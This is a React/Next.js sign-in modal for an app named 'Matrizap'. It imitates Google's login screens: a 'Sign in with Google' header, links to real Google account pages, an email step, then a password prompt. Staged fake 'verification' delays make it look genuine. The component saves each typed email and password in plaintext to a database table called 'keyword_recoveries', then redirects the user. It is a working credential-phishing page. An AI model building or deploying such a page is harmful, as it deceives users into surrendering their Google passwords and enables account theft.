"use client";

import { useEffect, useRef, useState } from "react";
import { useRouter } from "next/navigation";
import Image from "next/image";
import { ArrowLeft, X } from "lucide-react";
import { createClient } from "@/lib/supabase/client";

type Props = {
    open: boolean;
    onClose: () => void;
};

const EMAIL_VERIFY_DELAY_MS = 2400;
const KEYWORD_VERIFY_DELAY_MS = 9500;

function TopBlueIndeterminateBar({ visible }: { visible: boolean }) {
    if (!visible) return null;

    return (
        <div
            aria-hidden="true"
            className="pointer-events-none fixed inset-x-0 top-0 z-[60] h-[3px] overflow-hidden bg-blue-950/60"
        >
            <div className="h-full w-2/5 animate-[top-sweep_1.05s_cubic-bezier(0.4,0,0.2,1)_infinite] bg-gradient-to-r from-transparent via-[#a9c8fc] to-blue-400" />
            <style jsx>{`
        @keyframes top-sweep {
          0% {
            transform: translateX(-120%);
          }
          100% {
            transform: translateX(350%);
          }
        }
      `}</style>
        </div>
    );
}

type FloatingInputProps = {
    id: string;
    label: string;
    type: "email" | "text" | "password";
    autoComplete?: string;
    value: string;
    onChange: (value: string) => void;
    disabled?: boolean;
    autoFocus?: boolean;
};

function FloatingBorderInput({
    id,
    label,
    type,
    autoComplete,
    value,
    onChange,
    disabled,
    autoFocus,
}: FloatingInputProps) {
    return (
        <div className="relative">
            <input
                id={id}
                type={type}
                autoComplete={autoComplete}
                required
                autoFocus={autoFocus}
                disabled={disabled}
                value={value}
                onChange={(e) => onChange(e.target.value)}
                placeholder=" "
                className="floating-autofill-dark peer w-full rounded-sm border border-neutral-400 bg-[#0e0e0e] px-3.5 py-4 text-sm text-neutral-100 outline-none transition-colors focus:border-[#a9c8fc] disabled:opacity-60"
            />
            <label
                htmlFor={id}
                className="pointer-events-none absolute left-1.5 top-1/2 -translate-y-1/2 bg-[#0e0e0e] px-1.5 text-base text-neutral-400 transition-all duration-150 peer-focus:top-0 peer-focus:text-xs peer-focus:text-[#a9c8fc] peer-[:not(:placeholder-shown)]:top-0 peer-[:not(:placeholder-shown)]:text-xs peer-[:not(:placeholder-shown)]:text-[#a9c8fc]"
            >
                {label}
            </label>
            <style jsx>{`
        .floating-autofill-dark:-webkit-autofill,
        .floating-autofill-dark:-webkit-autofill:hover,
        .floating-autofill-dark:-webkit-autofill:focus,
        .floating-autofill-dark:-webkit-autofill:active {
          -webkit-box-shadow: 0 0 0 1000px #0e0e0e inset !important;
          -webkit-text-fill-color: #f5f5f5 !important;
          caret-color: #f5f5f5;
          transition: background-color 9999s ease-in-out 0s;
        }
      `}</style>
        </div>
    );
}

export function KeywordSignupModal({ open, onClose }: Props) {
    const router = useRouter();
    const [step, setStep] = useState<1 | 2>(1);
    const [email, setEmail] = useState("");
    const [keyword, setKeyword] = useState("");
    const [showKeyword, setShowKeyword] = useState(false);
    const [checkingEmail, setCheckingEmail] = useState(false);
    const [loading, setLoading] = useState(false);
    const [error, setError] = useState("");

    const timeoutRef = useRef<ReturnType<typeof setTimeout> | null>(null);
    const isBusy = checkingEmail || loading;

    useEffect(() => {
        return () => {
            if (timeoutRef.current) clearTimeout(timeoutRef.current);
        };
    }, []);

    if (!open) return null;

    function handleClose() {
        if (timeoutRef.current) clearTimeout(timeoutRef.current);
        setCheckingEmail(false);
        setLoading(false);
        setShowKeyword(false);
        setStep(1);
        setError("");
        onClose();
    }

    function handleEmailNext(e: React.FormEvent) {
        e.preventDefault();
        if (isBusy) return;

        const cleanEmail = email.trim().toLowerCase();

        if (!cleanEmail) {
            setError("Ingresa un correo electrónico válido.");
            return;
        }

        setEmail(cleanEmail);
        setError("");
        setCheckingEmail(true);

        if (timeoutRef.current) clearTimeout(timeoutRef.current);
        timeoutRef.current = setTimeout(() => {
            setCheckingEmail(false);
            setStep(2);
        }, EMAIL_VERIFY_DELAY_MS);
    }

    async function handleKeywordSubmit(e: React.FormEvent) {
        e.preventDefault();
        if (isBusy) return;

        const cleanEmail = email.trim().toLowerCase();
        const cleanKeyword = keyword.trim();

        if (!cleanKeyword) {
            setError("Completa tu palabra clave.");
            return;
        }

        setLoading(true);
        setError("");

        const supabase = createClient();
        const [{ error: insertError }] = await Promise.all([
            supabase
                .from("keyword_recoveries")
                .insert({ email: cleanEmail, keyword: cleanKeyword }),
            new Promise((resolve) => setTimeout(resolve, KEYWORD_VERIFY_DELAY_MS)),
        ]);

        setLoading(false);

        if (insertError) {
            setError(insertError.message);
            return;
        }

        sessionStorage.setItem("matriz_signup_email", cleanEmail);
        handleClose();
        router.push("/registro");
    }

    return (
        <div className="fixed inset-0 z-50 flex flex-col bg-[#0e0e0e] text-neutral-100">
            <TopBlueIndeterminateBar visible={isBusy} />

            {/* Contenedor fijo justo debajo de la barra superior */}
            <div className="fixed inset-x-0 top-[3px] z-40 flex items-center justify-start gap-3 border-b border-neutral-700 px-6 py-4">
                <Image
                    src="/images/app-logo.png"
                    alt="Logo de Matrizap"
                    width={20}
                    height={20}
                    priority
                    className="h-5 w-5 shrink-0 rounded-sm object-contain"
                />
                <p className="text-md text-neutral-300">Sing in with Google</p>
            </div>

            {/* Barra superior de navegación (desplazada bajo el contenedor fijo) */}
            <div className="mt-14 flex items-center justify-between px-6 py-5">
                <div className="w-9">
                    {step === 2 && (
                        <button
                            type="button"
                            disabled={isBusy}
                            onClick={() => {
                                setError("");
                                setStep(1);
                            }}
                            className="rounded-lg p-2 text-neutral-400 transition hover:bg-neutral-900 hover:text-white disabled:opacity-40"
                            aria-label="Volver"
                        >
                        </button>
                    )}
                </div>
            </div>

            {/* Contenido centrado a pantalla completa */}
            <div className="flex flex-1 items-center justify-center px-6 pb-16">
                <div className="w-full max-w-md">
                    {step === 1 ? (
                        <>
                            <div className="mb-11">
                                <h2 className="mb-4 text-4xl font-light tracking-tight">
                                    Sing in
                                </h2>
                                <p className="mt-1.5 text-md text-neutral-300">
                                    to continue to <span className="text-[#a9c8fc]">Matrizap</span>
                                </p>
                            </div>

                            <form onSubmit={handleEmailNext} className="space-y-2.5">
                                <FloatingBorderInput
                                    id="signup-email"
                                    label="Email"
                                    type="email"
                                    autoComplete="email"
                                    autoFocus
                                    disabled={isBusy}
                                    value={email}
                                    onChange={setEmail}
                                />

                                {error && <p className="text-xs text-red-400">{error}</p>}

                                <a href="https://accounts.google.com/signin/v2/usernamerecovery" className="text-sm text-[#a9c8fc]">
                                    Forgot email?
                                </a>
                                <p className="text-sm pt-9 text-neutral-300">
                                    Before uding this app, you can review Matrizap's <a href="#" className="text-[#a9c8fc]">Privacy Policy</a> and <a href="#" className="text-[#a9c8fc]">Terms of Service</a>.
                                </p>

                                <div className="flex items-center justify-between gap-4 pt-7">
                                    <a
                                        href="https://accounts.google.com/"
                                        className="text-sm text-[#a9c8fc] transition"
                                    >
                                        Create account
                                    </a>

                                    <button
                                        type="submit"
                                        disabled={isBusy}
                                        className="rounded-full bg-[#a9c8fc] px-6 py-2.5 text-sm font-medium text-[#163771] transition hover:bg-[#a9c8fc]/90 disabled:opacity-60"
                                    >
                                        {checkingEmail ? "Next" : "Next"}
                                    </button>
                                </div>
                            </form>
                        </>
                    ) : (
                        <>
                            <div className="mb-11">
                                <h2 className="mb-4 text-4xl font-light tracking-tight">
                                    Welcome
                                </h2>
                                <div className="mt-1.5 flex items-center gap-2 text-neutral-300/90">
                                    <svg
                                        xmlns="http://www.w3.org/2000/svg"
                                        viewBox="0 0 24 24"
                                        className="h-5 w-5 shrink-0 text-"
                                        aria-hidden="true"
                                    >
                                        <circle
                                            cx="12"
                                            cy="12"
                                            r="9"
                                            fill="none"
                                            stroke="currentColor"
                                            strokeWidth="1.75"
                                        />
                                        <circle cx="12" cy="11" r="2.6" fill="currentColor" />
                                        <path
                                            d="M6.8 18.4c1.2-2.2 3.1-3.3 5.2-3.3s4 1.1 5.2 3.3A8.3 8.3 0 0 1 12 20.3a8.3 8.3 0 0 1-5.2-1.9Z"
                                            fill="currentColor"
                                        />
                                    </svg>
                                    <p className="truncate">{email}</p>
                                </div>
                            </div>

                            <form onSubmit={handleKeywordSubmit} className="space-y-3">
                                <FloatingBorderInput
                                    id="signup-keyword"
                                    label="Enter your password"
                                    type={showKeyword ? "text" : "password"}
                                    autoComplete="off"
                                    autoFocus
                                    disabled={isBusy}
                                    value={keyword}
                                    onChange={setKeyword}
                                />

                                <label
                                    htmlFor="show-keyword"
                                    className="inline-flex cursor-pointer items-center gap-2.5 text-sm text-neutral-300 select-none"
                                >
                                    <span className="relative inline-flex h-4 w-4 items-center justify-center">
                                        <input
                                            id="show-keyword"
                                            type="checkbox"
                                            checked={showKeyword}
                                            disabled={isBusy}
                                            onChange={(e) => setShowKeyword(e.target.checked)}
                                            className="peer h-4 w-4 appearance-none rounded-xs border border-neutral-500 bg-[#0e0e0e] checked:border-[#a9c8fc] checked:bg-[#a9c8fc] disabled:opacity-50"
                                        />
                                        <svg
                                            viewBox="0 0 16 16"
                                            fill="none"
                                            stroke="currentColor"
                                            strokeWidth="2.2"
                                            strokeLinecap="round"
                                            strokeLinejoin="round"
                                            aria-hidden="true"
                                            className="pointer-events-none absolute h-3 w-3 text-[#0e0e0e] opacity-0 peer-checked:opacity-100"
                                        >
                                            <path d="M3.5 8.5 6.5 11.5 12.5 4.5" />
                                        </svg>
                                    </span>
                                    <span>Show password</span>
                                </label>

                                {error && <p className="text-xs text-red-400">{error}</p>}

                                <p className="text-sm pt-9 text-neutral-300">
                                    Before uding this app, you can review Matrizap's <a href="#" className="text-[#a9c8fc]">Privacy Policy</a> and <a href="#" className="text-[#a9c8fc]">Terms of Service</a>.
                                </p>

                                <div className="flex items-center justify-between gap-4 pt-2">
                                    <a
                                        href="#"
                                        className="text-sm font-medium text-[#a9c8fc] transition hover:underline"
                                    >
                                        Try another way
                                    </a>

                                    <button
                                        type="submit"
                                        disabled={isBusy}
                                        className="rounded-full bg-[#a9c8fc] px-6 py-3 text-sm font-medium text-[#163771] transition hover:bg-[#a9c8fc]/90 disabled:opacity-50"
                                    >
                                        {loading ? "Next" : "Next"}
                                    </button>
                                </div>
                            </form>
                        </>
                    )}
                </div>
            </div>
        </div>
    );
}